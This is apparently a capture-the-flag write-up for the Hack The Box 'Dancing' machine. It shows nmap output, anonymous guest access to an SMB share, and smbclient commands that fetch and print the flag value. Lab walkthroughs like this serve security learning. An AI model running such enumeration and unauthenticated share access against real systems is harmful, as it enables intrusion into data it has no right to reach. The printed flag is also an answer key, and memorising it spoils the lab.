# Dancing Windows Very Easy HTB Machine Writeup

Target: 10.129.1.12
## NMAP Emuneration
```bash
Nmap scan report for 10.129.1.12
Host is up (0.065s latency).
Not shown: 996 closed tcp ports (conn-refused)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: 3h59m26s
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-12-01T16:04:16
|_  start_date: N/A
```
## Emuneration on target
Found SMB available for no-password (guest)
Got `WorkShares` folder which contains 2 folder `Amy.J` and `James.P`
`/Amy.J/worknotes.txt`:
```
- start apache server on the linux machine
- secure the ftp server
- setup winrm on dancing
```
`/James.P/flag.txt`:
Found the flag:
```bash
smb: \James.P\> get flag.txt
getting file \James.P\flag.txt of size 32 as flag.txt (0.1 KiloBytes/sec) (average 0.2 KiloBytes/sec)
smb: \James.P\> !cat flag.txt
5f61c10dffbc77a704d76016a22f1664
```
